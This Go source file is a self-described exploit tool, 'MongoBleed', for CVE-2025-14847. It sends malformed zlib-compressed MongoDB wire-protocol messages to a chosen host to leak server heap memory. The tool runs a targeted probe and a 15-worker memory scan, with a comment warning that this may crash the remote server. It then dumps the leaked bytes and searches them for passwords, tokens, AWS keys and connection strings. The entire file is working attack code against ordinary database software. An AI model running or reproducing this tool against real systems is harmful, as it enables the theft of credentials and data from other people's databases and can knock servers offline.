package main

import (
	"bytes"
	"compress/zlib"
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"net"
	"regexp"
	"strings"
	"sync"
	"time"
)

// ANSI color codes
const (
	colorReset  = "\033[0m"
	colorRed    = "\033[31m"
	colorGreen  = "\033[32m"
	colorYellow = "\033[33m"
	colorBlue   = "\033[34m"
	colorPurple = "\033[35m"
	colorCyan   = "\033[36m"
	colorWhite  = "\033[37m"
	colorBold   = "\033[1m"
)

type LeakResult struct {
	Offset int
	Data   []byte
}

func int32Bytes(i int32) []byte {
	buf := make([]byte, 4)
	binary.LittleEndian.PutUint32(buf, uint32(i))
	return buf
}

func buildScanProbe(docLen int32) []byte {
	content := []byte{0x10, 'a', 0x00, 0x01, 0x00, 0x00, 0x00}
	bson := append(int32Bytes(docLen), content...)

	opMsg := append(int32Bytes(0), 0x00)
	opMsg = append(opMsg, bson...)

	var buf bytes.Buffer
	w := zlib.NewWriter(&buf)
	w.Write(opMsg)
	w.Close()

	payload := int32Bytes(2013)
	payload = append(payload, int32Bytes(docLen+500)...)
	payload = append(payload, 0x02)
	payload = append(payload, buf.Bytes()...)

	msgLen := int32(16 + len(payload))
	header := int32Bytes(msgLen)
	header = append(header, int32Bytes(1)...)
	header = append(header, int32Bytes(0)...)
	header = append(header, int32Bytes(2012)...)

	return append(header, payload...)
}

func buildTargetedProbe(tag string) []byte {
	if tag == "" {
		tag = "BLEED" // Err handling.
	}

	tagBytes := []byte(tag)
	if len(tagBytes) > 8 {
		tagBytes = tagBytes[:8]
	}
	for len(tagBytes) < 8 {
		tagBytes = append(tagBytes, 0x00)
	}

	uncompressed := []byte{
		0x00, 0x00, 0x00, 0x00, 0x00,
		0xfb, 0x1f,
		0x00, 0x00,
		0x05, '_', 'i', 'd', 0x00,
		0x00, 0x10, 0x00, 0x00, 0x00,
	}
	uncompressed = append(uncompressed, tagBytes...)
	uncompressed = append(uncompressed, bytes.Repeat([]byte{0x00}, 24-len(tagBytes))...)

	var buf bytes.Buffer
	w, _ := zlib.NewWriterLevel(&buf, 7)
	w.Write(uncompressed)
	w.Close()
	compressed := buf.Bytes()

	targetSize := 90
	if len(compressed) < targetSize {
		compressed = append(compressed, bytes.Repeat([]byte{0x00}, targetSize-len(compressed))...)
	} else if len(compressed) > targetSize {
		compressed = compressed[:targetSize]
	}

	payload := int32Bytes(2013)
	payload = append(payload, int32Bytes(8866)...)
	payload = append(payload, 0x02)
	payload = append(payload, compressed...)

	msgLen := int32(16 + len(payload))
	header := int32Bytes(msgLen)
	header = append(header, int32Bytes(0xadde)...)
	header = append(header, int32Bytes(0)...)
	header = append(header, int32Bytes(2012)...)

	return append(header, payload...)
}

func sendProbe(host string, port int, payload []byte, useSSL bool) ([]byte, error) {
	addr := fmt.Sprintf("%s:%d", host, port)
	var conn net.Conn
	var err error

	if useSSL {
		config := &tls.Config{InsecureSkipVerify: true}
		conn, err = tls.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second}, "tcp", addr, config)
	} else {
		conn, err = net.DialTimeout("tcp", addr, 3*time.Second)
	}

	if err != nil {
		return nil, err
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(2 * time.Second))

	_, err = conn.Write(payload)
	if err != nil {
		return nil, err
	}

	response := []byte{}
	buf := make([]byte, 4096)

	for {
		if len(response) >= 4 {
			expectedLen := binary.LittleEndian.Uint32(response[:4])
			if uint32(len(response)) >= expectedLen {
				break
			}
		}

		n, err := conn.Read(buf)
		if n > 0 {
			response = append(response, buf[:n]...)
		}
		if err != nil {
			break
		}
	}

	return response, nil
}

func extractLeaks(response []byte) [][]byte {
	if len(response) < 20 {
		return nil
	}

	msgLen := binary.LittleEndian.Uint32(response[:4])
	if msgLen > uint32(len(response)) {
		return nil
	}

	opcode := binary.LittleEndian.Uint32(response[12:16])
	var raw []byte

	if opcode == 2012 && len(response) > 25 {
		r, err := zlib.NewReader(bytes.NewReader(response[25:msgLen]))
		if err == nil {
			raw, _ = io.ReadAll(r)
			r.Close()
		}
	} else if len(response) > 16 {
		raw = response[16:msgLen]
	}

	if raw == nil {
		return nil
	}

	leaks := [][]byte{}
	seen := make(map[string]bool)

	fieldRe := regexp.MustCompile(`field name '([^']+)'`)
	for _, match := range fieldRe.FindAllSubmatch(raw, -1) {
		if len(match) > 1 {
			data := match[1]
			if len(data) == 0 || bytes.Equal(data, []byte("?")) ||
				bytes.Equal(data, []byte("a")) || bytes.Equal(data, []byte("$db")) ||
				bytes.Equal(data, []byte("ping")) {
				continue
			}
			key := string(data)
			if !seen[key] {
				seen[key] = true
				leaks = append(leaks, data)
			}
		}
	}

	typeRe := regexp.MustCompile(`type (\d+)`)
	for _, match := range typeRe.FindAllSubmatch(raw, -1) {
		if len(match) > 1 {
			var typeNum int
			fmt.Sscanf(string(match[1]), "%d", &typeNum)
			data := []byte{byte(typeNum & 0xFF)}
			key := string(data)
			if !seen[key] {
				seen[key] = true
				leaks = append(leaks, data)
			}
		}
	}

	zlibIdx := bytes.Index(response, []byte{0x78, 0x9c}) // zlib magic (max)
	if zlibIdx == -1 {
		zlibIdx = bytes.Index(response, []byte{0x78, 0xda}) // basic zlib
	}
	if zlibIdx != -1 && zlibIdx < len(response)-2 {
		r, err := zlib.NewReader(bytes.NewReader(response[zlibIdx:]))
		if err == nil {
			decompressed, _ := io.ReadAll(r)
			r.Close()
			if len(decompressed) > 0 && !seen["_raw"] {
				leaks = append(leaks, decompressed)
				seen["_raw"] = true
			}
		}
	}

	return leaks
}

func printHexdump(data []byte, label string, color string) {
	if len(data) == 0 {
		return
	}

	fmt.Printf("%s%s=== %s (%d bytes) ===%s\n", colorBold, color, label, len(data), colorReset)
	for i := 0; i < len(data); i += 16 {
		end := i + 16
		if end > len(data) {
			end = len(data)
		}
		chunk := data[i:end]

		hexPart := ""
		for j, b := range chunk {
			if j > 0 {
				hexPart += " "
			}
			hexPart += fmt.Sprintf("%02x", b)
		}

		asciiPart := ""
		for _, b := range chunk {
			if b >= 32 && b < 127 {
				asciiPart += string(b)
			} else {
				asciiPart += "."
			}
		}

		fmt.Printf("%s%04x%s  %-48s  %s|%s|%s\n",
			colorCyan, i, colorReset,
			hexPart,
			colorYellow, asciiPart, colorReset)
	}
}

func scanMemory(host string, port int, useSSL, verbose bool) map[string][]byte {
	const (
		minOffset = 50
		maxOffset = 4096
		workers   = 15 // max workers - set higher for faster but you may crash remote server
	)

	if verbose {
		fmt.Printf("%s[*] Scanning memory regions (offsets %d-%d, %d workers)%s\n\n",
			colorBlue, minOffset, maxOffset, workers, colorReset)
	}

	resultChan := make(chan *LeakResult, 200)
	offsetChan := make(chan int, maxOffset-minOffset)
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for offset := range offsetChan {
				payload := buildScanProbe(int32(offset))
				response, err := sendProbe(host, port, payload, useSSL)
				if err != nil {
					continue
				}

				leaks := extractLeaks(response)
				for _, data := range leaks {
					resultChan <- &LeakResult{
						Offset: offset,
						Data:   data,
					}
				}
			}
		}()
	}

	go func() {
		for offset := minOffset; offset <= maxOffset; offset++ {
			offsetChan <- offset
		}
		close(offsetChan)
	}()

	go func() {
		wg.Wait()
		close(resultChan)
	}()

	collected := make(map[string][]byte)
	for result := range resultChan {
		key := string(result.Data)
		if _, exists := collected[key]; !exists {
			collected[key] = result.Data

			if len(result.Data) > 4 && verbose {
				fmt.Printf("%s[+] offset=%-5d len=%-4d%s\n", colorGreen, result.Offset, len(result.Data), colorReset)
			}
		}
	}

	return collected
}

func targetedAttack(host string, port int, tag string, attempts int, useSSL, verbose bool) map[string][]byte {
	if verbose {
		fmt.Printf("%s[*] Running targeted probes (tag: %s, attempts: %d)%s\n\n",
			colorBlue, tag, attempts, colorReset)
	}

	collected := make(map[string][]byte)

	for i := 1; i <= attempts; i++ {
		payload := buildTargetedProbe(tag)
		response, err := sendProbe(host, port, payload, useSSL)
		if err != nil {
			continue
		}

		leaks := extractLeaks(response)
		for _, data := range leaks {
			key := string(data)
			if _, exists := collected[key]; !exists {
				collected[key] = data

				if verbose && len(data) > 0 {
					fmt.Printf("%s[+] attempt=%-3d len=%-4d%s\n", colorGreen, i, len(data), colorReset)
				}
			}
		}
	}

	return collected
}

func main() {
	target := flag.String("t", "", "Target host")
	port := flag.Int("p", 27017, "Target port")
	attempts := flag.Int("a", 50, "Number of targeted attempts")
	tag := flag.String("tag", "BLEED", "Custom tag for targeted mode (default: BLEED)")
	useSSL := flag.Bool("ssl", false, "Use TLS connection")
	verbose := flag.Bool("v", false, "Verbose output")

	flag.Parse()

	if *target == "" {
		fmt.Printf("%s%sMONGOBLEED - CVE-2025-14847%s\n\n", colorBold, colorRed, colorReset)
		fmt.Println("Usage: mongobleed -t <target> [options]")
		fmt.Println("\nOptions:")
		flag.PrintDefaults()
		return
	}

	sslMode := "plain"
	if *useSSL {
		sslMode = "TLS"
	}

	fmt.Printf("%s%sMongoBleed Tool, v0.1 - Nicholas Albright (@NMA-IO)%s\n", colorBold, colorRed, colorReset)
	fmt.Printf("%sCVE-2025-14847 MongoDB Memory Leak Exploit%s\n\n", colorYellow, colorReset)
	fmt.Printf("%s[*] Target: %s%s%s:%d (%s)%s\n", colorBlue, colorWhite, *target, colorBlue, *port, sslMode, colorReset)
	fmt.Printf("\n%s%s=== Attack 1: Targeted Injection ===%s\n", colorBold, colorPurple, colorReset)
	targetedLeaks := targetedAttack(*target, *port, *tag, *attempts, *useSSL, *verbose)
	fmt.Printf("\n%s%s=== Attack 2: Memory Region Scan ===%s\n", colorBold, colorPurple, colorReset)
	scanLeaks := scanMemory(*target, *port, *useSSL, *verbose)

	allLeaks := make(map[string][]byte)
	for k, v := range targetedLeaks {
		allLeaks[k] = v
	}
	for k, v := range scanLeaks {
		allLeaks[k] = v
	}
	totalBytes := 0
	for _, v := range allLeaks {
		totalBytes += len(v)
	}

	fmt.Printf("\n%s%s=== Results ===%s\n", colorBold, colorGreen, colorReset)
	fmt.Printf("%sTotal leaked: %s%d%s bytes\n", colorWhite, colorGreen, totalBytes, colorReset)
	fmt.Printf("%sUnique fragments: %s%d%s\n\n", colorWhite, colorGreen, len(allLeaks), colorReset)

	if len(allLeaks) > 0 {
		allData := []byte{}
		for _, v := range allLeaks {
			if len(v) > 4 {
				printHexdump(v, "Leaked Fragment", colorCyan)
				fmt.Println()
			}
			allData = append(allData, v...)
		}

		if len(allData) > 0 {
			printHexdump(allData, "Combined Leaked Data", colorYellow)
		}

		fmt.Printf("\n%s%s=== Secret Scan ===%s\n", colorBold, colorRed, colorReset)
		secrets := []string{"password", "secret", "key", "token", "admin", "mongodb://", "Bearer", "AWS", "lambda"}
		lowerData := bytes.ToLower(allData)
		found := false
		for _, s := range secrets {
			if bytes.Contains(lowerData, []byte(strings.ToLower(s))) {
				fmt.Printf("%s[!] Found pattern: %s%s\n", colorRed, s, colorReset)
				found = true
			}
		}
		if !found {
			fmt.Printf("%s[*] No common secret patterns detected%s\n", colorWhite, colorReset)
		}
	} else {
		fmt.Printf("%s[!] No leaks detected%s\n", colorYellow, colorReset)
	}

	fmt.Printf("\n%s[*] Scan complete%s\n", colorGreen, colorReset)
}
